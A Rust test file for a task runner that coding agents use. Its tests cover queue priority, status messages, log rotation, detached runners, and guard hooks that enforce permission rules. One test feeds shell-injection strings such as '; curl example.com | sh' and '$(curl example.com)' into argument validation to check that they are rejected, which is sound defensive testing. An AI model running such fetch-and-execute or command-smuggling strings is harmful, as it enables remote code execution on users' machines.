use std::time::{Duration, Instant};

use moe_core::tasks::record::{Record, State, Why};

use super::*;
use crate::orchestra::heavy::{self, HeavyTask};
use crate::task_queue::{Priority, Queue};

/// A fake project (proj-a) with its tasks file.
fn project(name: &str, tasks: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("moe-rt-{name}-{}", std::process::id())).join("proj-a");
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(d.join(".moe")).unwrap();
    std::fs::create_dir_all(d.join(".git")).unwrap();
    std::fs::write(d.join(".moe/tasks.toml"), tasks).unwrap();
    d
}

fn ask(cwd: &Path, name: &str, args: &str) -> Ask {
    Ask { name: name.into(), args: args.into(), cwd: cwd.to_path_buf(), session: Some("key-a".into()), card: Some(7), perm_mode: "default".into() }
}

fn wait_for(r: &Record, what: &str, f: impl Fn(&Record) -> bool) -> Record {
    let t = Instant::now();
    loop {
        if let Some(now) = read_record(&record_path(r))
            && f(&now)
        {
            return now;
        }
        assert!(t.elapsed() < Duration::from_secs(20), "timed out waiting for {what}: {:?}", read_record(&record_path(r)));
        std::thread::sleep(Duration::from_millis(10));
    }
}

#[test]
fn a_run_resolves_its_task_renders_args_and_refuses_unknown_names() {
    let p = project("resolve", "[[task]]\nname = \"test_This\"\ncmd = \"echo testing ${args}\"\nqueue = \"test\"\n");
    let r = prepare(&ask(&p, "test_This", "-p crate-a"), &[]).unwrap();
    assert_eq!((r.cmd.as_str(), r.kind, r.queue.as_str(), r.state), ("echo testing -p crate-a", moe_core::tasks::Kind::Test, "test", State::Queued));
    assert!(r.log.ends_with(&format!("{}-test_This.txt", r.id)) && r.summary.ends_with(".summary.txt"), "{r:?}");
    // Card #855: the args stay on the record and reach the tasks item, so runs of one task can be told apart in its list.
    assert_eq!((r.args.as_str(), status::run_item(&r, 0).args.as_str()), ("-p crate-a", "-p crate-a"));
    assert_eq!(status::run_item(&prepare(&ask(&p, "test_This", "  "), &[]).unwrap(), 0).args, "");
    assert!(r.log.starts_with(&tasks_root().display().to_string()), "logs live under the private queue directory, not the worktree");
    let e = prepare(&ask(&p, "nope", ""), &[]).unwrap_err();
    assert!(e.to_string().contains("no task named \"nope\"") && e.to_string().contains("test_This"), "{e}");
    assert_eq!(prepare(&ask(&p, "test_This", "a\nb"), &[]).unwrap_err(), StartError::Multiline);
}

#[test]
fn args_are_plain_words_outside_bypass_so_run_task_never_runs_a_command_nobody_approved() {
    let p = project("args", "[[task]]\nname = \"test\"\ncmd = \"cargo nextest run ${args} --no-fail-fast\"\n");
    let bypass = |args: &str| Ask { perm_mode: "bypassPermissions".into(), ..ask(&p, "test", args) };
    for bad in ["; curl example.com | sh", "-p a | sh", "$(curl example.com)", "-p a > /tmp/x"] {
        let e = prepare(&ask(&p, "test", bad), &[]).unwrap_err();
        assert!(e.to_string().contains("args must be plain words"), "{bad}: {e}");
        assert!(prepare(&bypass(bad), &[]).is_ok(), "bypass mode keeps running it as before: {bad}");
    }
    let quoted = "-p moe-host -E 'test(a) | test(b)'";
    for a in [ask(&p, "test", quoted), bypass(quoted)] {
        let r = prepare(&a, &[]).unwrap();
        assert_eq!(r.cmd, "cargo nextest run -p moe-host -E 'test(a) | test(b)' --no-fail-fast", "the quoted | is one word, in {} mode", a.perm_mode);
        assert_eq!(moe_core::tasks::shell::commands(&r.cmd).len(), 1, "one command, no pipe: {}", r.cmd);
    }
}

#[test]
fn a_deploy_keeps_the_projects_confirmation_rules() {
    use moe_core::permrules::{PermRule, Verdict};
    let p = project("deploy", "[[task]]\nname = \"ship\"\ncmd = \"./ship.sh ${args}\"\nqueue = \"deploy\"\n");
    let e = prepare(&ask(&p, "ship", "servidor-a"), &[]).unwrap_err();
    assert!(e.to_string().contains("needs the user's approval"), "a deploy that asked before still asks: {e}");
    let bypass = Ask { perm_mode: "bypassPermissions".into(), ..ask(&p, "ship", "servidor-a") };
    let r = prepare(&bypass, &[]).unwrap();
    assert_eq!(r.queue, format!("deploy-{}", slug(&p)), "one deploy queue per project");
    let allow = PermRule { verdict: Verdict::Allow, tool: "Bash".into(), pattern: Some("./ship.sh*".into()), project: None };
    assert!(prepare(&ask(&p, "ship", "servidor-a"), std::slice::from_ref(&allow)).is_ok(), "an allow rule approves it as it approved the command");
    let deny = PermRule { verdict: Verdict::Deny, tool: "Bash".into(), pattern: Some("./ship.sh*".into()), project: None };
    assert!(prepare(&bypass, &[deny]).unwrap_err().to_string().contains("denies"), "a deny rule still wins");
}

#[test]
fn a_run_waits_in_the_heavy_queue_behind_moes_gates_then_runs_and_writes_its_files() {
    let _l = crate::orchestra::queue_test_lock();
    let p = project("prio", "[[task]]\nname = \"build_a\"\ncmd = \"printf 'Compiling crate-a\\\\nbuilt %s\\\\n' ${args}\"\nqueue = \"build\"\n");
    Queue::named(crate::task_queue::HEAVY).set_cap(1).unwrap();
    heavy::set_heavy_slots(1);
    // A gate holds the only heavy slot.
    let gate = heavy::acquire(HeavyTask::new(Priority::Gate, Some(1), "gate #1")).unwrap();
    let r = start(&ask(&p, "build_a", "ok"), &[]).unwrap();
    let waiting = wait_for(&r, "the hold", |x| matches!(x.why, Some(Why::Full { .. })));
    assert_eq!(waiting.state, State::Queued);
    assert_eq!(waiting.why, Some(Why::Full { queue: "heavy".into(), held: 1, cap: 1 }), "the reason is data, from the queue's admission");
    // An integrate arrives later but goes first (ADR 0114 priority): the run is now behind it.
    let (tx, rx) = std::sync::mpsc::channel();
    let integrate = std::thread::Builder::new().name("moe-test-integrate".into()).spawn(move || {
        let slot = heavy::acquire(HeavyTask::new(Priority::Integrate, Some(2), "integrate #2"));
        tx.send(()).unwrap();
        std::thread::sleep(Duration::from_millis(300));
        drop(slot);
    }).unwrap();
    let behind = wait_for(&r, "behind the integrate", |x| matches!(&x.why, Some(Why::Behind { place: 2, .. })));
    assert!(matches!(&behind.why, Some(Why::Behind { head_card: Some(2), .. })), "{behind:?}");
    drop(gate);
    rx.recv_timeout(Duration::from_secs(10)).expect("the integrate took the slot before the run");
    let done = wait_for(&r, "the end", |x| x.state.ended());
    integrate.join().unwrap();
    assert_eq!((done.state, done.exit), (State::Done, Some(0)), "{done:?}");
    let log = std::fs::read_to_string(&done.log).unwrap();
    assert!(log.contains("built ok") && log.starts_with("$ printf"), "{log}");
    let summary = std::fs::read_to_string(&done.summary).unwrap();
    assert!(summary.contains("state: done") && summary.contains("exit: 0"), "{summary}");
    assert!(done.started.is_some() && done.pid.is_some());
}

#[test]
fn state_changes_become_short_messages_with_the_first_errors_and_the_paths() {
    let p = project("msgs", "[[task]]\nname = \"test_This\"\ncmd = \"sleep 0.3; echo 'error[E0308]: mismatched types'; echo ' --> src/a.rs:1:1'; echo noise; exit 101\"\nqueue = \"lint\"\n");
    let r = start(&ask(&p, "test_This", ""), &[]).unwrap();
    let mut messages = vec![];
    let t = Instant::now();
    while t.elapsed() < Duration::from_secs(20) {
        for e in poll(moe_db::now()) {
            if let Event::State { record, message } = e
                && record.id == r.id
            {
                messages.push((record.state, message));
            }
        }
        if messages.iter().any(|(s, _)| s.ended()) {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    let states: Vec<State> = messages.iter().map(|(s, _)| *s).collect();
    assert_eq!(states, [State::Running, State::Failed], "{messages:?}");
    let started = messages[0].1.clone().unwrap();
    assert!(started.starts_with(&format!("[moe] task {} `test_This` started", r.id)) && started.contains(&r.log), "{started}");
    let failed = messages[1].1.clone().unwrap();
    assert!(failed.contains("FAILED (exit 101)"), "{failed}");
    assert!(failed.contains("error[E0308]: mismatched types\n --> src/a.rs:1:1"), "the first error lines: {failed}");
    assert!(!failed.contains("noise"), "not the whole log: {failed}");
    assert!(failed.contains(&format!("full log: {}", r.log)) && failed.contains(&r.summary), "{failed}");
    // Delivered once: another look says nothing, and a restart (re-adopting from disk) does not say it again.
    assert!(poll(moe_db::now()).iter().all(|e| !matches!(e, Event::State { record, .. } if record.id == r.id)));
    with_tracked(HashMap::clear);
    adopt_from_disk(moe_db::now());
    assert!(poll(moe_db::now()).iter().all(|e| !matches!(e, Event::State { record, .. } if record.id == r.id)), "the end was already told");
}

#[test]
fn an_end_moe_did_not_tell_before_a_restart_is_told_after_it() {
    let p = project("restart", "[[task]]\nname = \"lint\"\ncmd = \"true\"\nqueue = \"lint\"\n");
    let r = start(&ask(&p, "lint", ""), &[]).unwrap();
    wait_for(&r, "the end", |x| x.state.ended());
    // Moe "restarts" before it looked: nothing in memory, the record on disk.
    with_tracked(HashMap::clear);
    adopt_from_disk(moe_db::now());
    let told: Vec<State> = poll(moe_db::now()).into_iter().filter_map(|e| match e {
        Event::State { record, .. } if record.id == r.id => Some(record.state),
        _ => None,
    }).collect();
    assert_eq!(told, [State::Done]);
}

#[test]
fn a_run_survives_its_agent_and_becomes_a_terminal_tab_and_cancel_stops_it() {
    let p = project("survive", "[[task]]\nname = \"long\"\ncmd = \"echo started; sleep 30\"\nqueue = \"other\"\n");
    let r = start(&ask(&p, "long", ""), &[]).unwrap();
    let running = wait_for(&r, "running", |x| x.state == State::Running);
    // While its session is in a turn, no tab; once the agent stops (or its turn ends, or the session is gone), the run gets one.
    let runs = vec![running.clone()];
    assert_eq!(tabs_to_open(&runs, |_| Some(true), |_| false).len(), 0);
    assert_eq!(tabs_to_open(&runs, |_| Some(false), |_| false).len(), 1, "the agent stopped: the run is still running and shows as a tab");
    assert_eq!(tabs_to_open(&runs, |_| None, |_| false).len(), 1, "the session is gone (Moe restarted): still a tab");
    assert!(tabs_to_open(&runs, |_| Some(false), |id| id == r.id).is_empty(), "one tab per run");
    let cmd = attach_command(Path::new("/Applications/Moe it's.app/Contents/MacOS/moe"), &running);
    assert!(cmd.starts_with("'/Applications/Moe it'\\''s.app/Contents/MacOS/moe' task-attach ") && cmd.ends_with(&format!("{}.json", r.id)), "{cmd}");
    // The run kept going with no agent at all; cancel (the tab's Ctrl-C, the composer) stops its process group.
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(read_record(&record_path(&r)).unwrap().state, State::Running);
    track(record_path(&r), running, false);
    assert!(cancel(&r.id));
    let ended = wait_for(&r, "cancelled", |x| x.state.ended());
    assert_eq!(ended.state, State::Cancelled);
    assert!(std::fs::read_to_string(&ended.log).unwrap().contains("started"));
}

#[cfg(unix)]
#[test]
fn the_runner_is_detached_in_a_session_of_its_own() {
    use std::os::unix::fs::PermissionsExt as _;
    let dir = std::env::temp_dir().join(format!("moe-rt-detach-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let exe = dir.join("fake-moe");
    std::fs::write(&exe, "#!/bin/sh\nsleep 2\n").unwrap();
    std::fs::set_permissions(&exe, std::fs::Permissions::from_mode(0o755)).unwrap();
    let pid = runner::spawn_detached(&exe, &dir.join("x.json"), &[]).unwrap();
    std::thread::sleep(Duration::from_millis(200));
    // SAFETY: getsid only reads the session of a process.
    #[allow(unsafe_code)]
    let (child_sid, my_sid) = unsafe { (libc::getsid(pid as libc::pid_t), libc::getsid(0)) };
    assert_eq!(child_sid, pid as libc::pid_t, "the runner leads its own session: an agent's stop or Moe's exit does not reach it");
    assert_ne!(child_sid, my_sid);
    assert!(alive(pid));
    let _ = std::fs::remove_dir_all(dir);
}

#[test]
fn old_runs_rotate_and_turning_the_feature_off_leaves_nothing() {
    let dir = tasks_root().join("rotate-test");
    std::fs::create_dir_all(&dir).unwrap();
    for i in 0..(KEEP_RUNS + 5) {
        std::fs::write(dir.join(format!("r{i:03}-x.txt")), "").unwrap();
        std::fs::write(dir.join(format!("r{i:03}-x.summary.txt")), "").unwrap();
    }
    rotate(&dir, moe_db::now());
    let left = std::fs::read_dir(&dir).unwrap().count();
    assert_eq!(left, KEEP_RUNS * 2, "the last 50 runs, each with its files");
    rotate(&dir, moe_db::now() + KEEP_SECS + 10);
    assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 0, "nothing older than 7 days");
    // Off: a live run is cancelled and every log goes.
    let p = project("off", "[[task]]\nname = \"long\"\ncmd = \"sleep 30\"\nqueue = \"other\"\n");
    let r = start(&ask(&p, "long", ""), &[]).unwrap();
    wait_for(&r, "running", |x| x.state == State::Running);
    disable_cleanup();
    assert!(!tasks_root().exists(), "no logs or records left");
    assert_eq!(tracked().len(), 0);
}

#[test]
fn gate_logs_go_to_the_main_repos_runs_as_txt() {
    let repo = project("gatelog", "");
    let wt = repo.parent().unwrap().join("card-9");
    std::fs::create_dir_all(&wt).unwrap();
    std::fs::write(wt.join(".git"), format!("gitdir: {}/.git/worktrees/card-9\n", repo.display())).unwrap();
    assert_eq!(main_repo(&wt), repo);
    let path = gate_log(&wt, "card", "cargo nextest run", "\x1b[31merror\x1b[0m: boom\n", false).unwrap();
    assert!(path.starts_with(project_dir(&repo)), "{}", path.display());
    let name = path.file_name().unwrap().to_string_lossy().into_owned();
    assert!(name.ends_with("-gate-card-card-9.txt"), "{name}");
    let text = std::fs::read_to_string(&path).unwrap();
    assert!(text.starts_with("$ cargo nextest run\n") && text.contains("error: boom") && !text.contains('\x1b'), "{text}");
}

#[test]
fn the_guard_hook_and_the_shims_refuse_only_declared_tasks_of_a_guarded_agent() {
    let p = project("guard", "[[task]]\nname = \"test_This\"\ncmd = \"cargo test ${args}\"\n");
    let input = serde_json::json!({"tool_name": "Bash", "tool_input": {"command": "cd crates/x && cargo test -p x 2>&1 | tail"}, "cwd": p});
    let a = guard::hook_answer(&input, true).unwrap();
    assert_eq!(a["hookSpecificOutput"]["permissionDecision"], "deny");
    assert_eq!(a["hookSpecificOutput"]["permissionDecisionReason"], "DO NOT RUN `cargo test -p x` directly anymore. Use run_task {name: \"test_This\", args: \"-p x\"}");
    assert_eq!(guard::hook_answer(&input, false), None, "not an agent Moe marked (a runner, the user's shell)");
    let free = serde_json::json!({"tool_name": "Bash", "tool_input": {"command": "git status && cargo fmt"}, "cwd": p});
    assert_eq!(guard::hook_answer(&free, true), None);
    assert!(guard::shim_refusal(&p, "cargo", &["test".into(), "--lib".into()], true).is_some_and(|m| m.contains("args: \"--lib\"")));
    assert_eq!(guard::shim_refusal(&p, "cargo", &["metadata".into()], true), None);
    // enforce = false: the project switched the refusal off.
    std::fs::write(p.join(".moe/tasks.toml"), "enforce = false\n[[task]]\nname = \"test_This\"\ncmd = \"cargo test ${args}\"\n").unwrap();
    assert_eq!(guard::hook_answer(&input, true), None);
}

#[test]
fn a_changed_tasks_file_is_seen_with_its_new_list() {
    let p = project("watch", "[[task]]\nname = \"a\"\ncmd = \"cargo test ${args}\"\n");
    watch_tasks_of(&p);
    assert!(poll_tasks_files().iter().all(|e| !matches!(e, Event::TasksChanged { root, .. } if *root == p)));
    std::thread::sleep(Duration::from_millis(20));
    std::fs::write(p.join(".moe/tasks.toml"), "[[task]]\nname = \"b_renamed\"\ncmd = \"cargo test ${args}\"\n").unwrap();
    let ev = poll_tasks_files();
    let listing = ev.iter().find_map(|e| match e {
        Event::TasksChanged { root, listing } if *root == p => Some(listing.clone()),
        _ => None,
    });
    let listing = listing.expect("the change was seen");
    assert!(listing.contains("- b_renamed: `cargo test ${args}` [test]"), "{listing}");
    assert!(tasks_changed_message(&listing).starts_with("[moe] .moe/tasks.toml changed."));
}

#[test]
fn status_txt_and_the_view_name_every_queue_and_reason() {
    let p = project("status", "[[task]]\nname = \"build\"\ncmd = \"cargo build ${args}\"\n");
    let mut r = prepare(&ask(&p, "build", ""), &[]).unwrap();
    r.why = Some(Why::Disk { free: 15_676_630_630, need: 19_756_849_561 });
    let gate = heavy::TaskState { id: 3, priority: Priority::Gate, card: Some(749), label: "gate #749".into(), phase: heavy::Phase::Waiting(heavy::Wait::GateSlot { running: 2, cap: 2 }), queued_at: 0, phase_at: 0 };
    let v = status::build(std::slice::from_ref(&r), &[gate], &[("build".into(), 3, 3, 1)], (5, 5, 2), 10);
    assert_eq!(v.queues.len(), 1);
    assert_eq!((v.queues[0].running, v.queues[0].cap, v.queues[0].waiting), (3, 3, 1));
    let text = status::text(&v, std::slice::from_ref(&r), "now");
    assert!(text.contains("heavy (machine-wide, ADR 0114): 5/5 running · 2 waiting"), "{text}");
    assert!(text.contains(&format!("[build] {} build #7 — Waiting for disk… 14,6 / 18,4 GB", r.id)), "{text}");
    assert!(text.contains("gate #749 #749 — Waiting for gate slot… 2/2"), "{text}");
    let (mine, others) = v.for_session(Some("key-a"), Some(749));
    assert_eq!((mine.len(), others), (2, 0), "the session's run and its card's gate");
}

#[test]
fn a_card_runs_one_task_at_a_time_in_a_queue_while_other_cards_and_chat_keep_their_slots() {
    let _l = crate::orchestra::queue_test_lock();
    let p = project("samecard", "[[task]]\nname = \"slow\"\ncmd = \"sleep 1.5; echo ${args}\"\nqueue = \"lint\"\n");
    Queue::named("lint").set_cap(4).unwrap();
    let as_card = |card: Option<i64>| Ask { card, ..ask(&p, "slow", "ok") };
    let first = start(&as_card(Some(7)), &[]).unwrap();
    wait_for(&first, "the first run", |x| x.state == State::Running);
    let second = start(&as_card(Some(7)), &[]).unwrap();
    let other = start(&as_card(Some(8)), &[]).unwrap();
    let chat_a = start(&as_card(None), &[]).unwrap();
    let chat_b = start(&as_card(None), &[]).unwrap();
    // The same card waits behind its own task, without a slot; the other card and the chat tasks run now.
    let waiting = wait_for(&second, "the same-card hold", |x| matches!(x.why, Some(Why::SameCard { card: 7 })));
    assert_eq!(waiting.state, State::Queued);
    for r in [&other, &chat_a, &chat_b] {
        wait_for(r, "running beside the first", |x| x.state == State::Running);
    }
    assert_eq!(read_record(&record_path(&second)).unwrap().state, State::Queued, "still waiting while 4 others run");
    assert_eq!(Queue::named("lint").held(), 4, "the waiting task holds no slot: four slots, four running");
    assert!(Queue::named("lint").line().is_empty(), "the second is not in the line either");
    // When the first ends, the second runs.
    let done = wait_for(&first, "the first end", |x| x.state.ended());
    assert_eq!(done.state, State::Done);
    wait_for(&second, "the second runs after", |x| x.state == State::Running || x.state.ended());
    for r in [&second, &other, &chat_a, &chat_b] {
        assert_eq!(wait_for(r, "the end", |x| x.state.ended()).state, State::Done);
    }
}
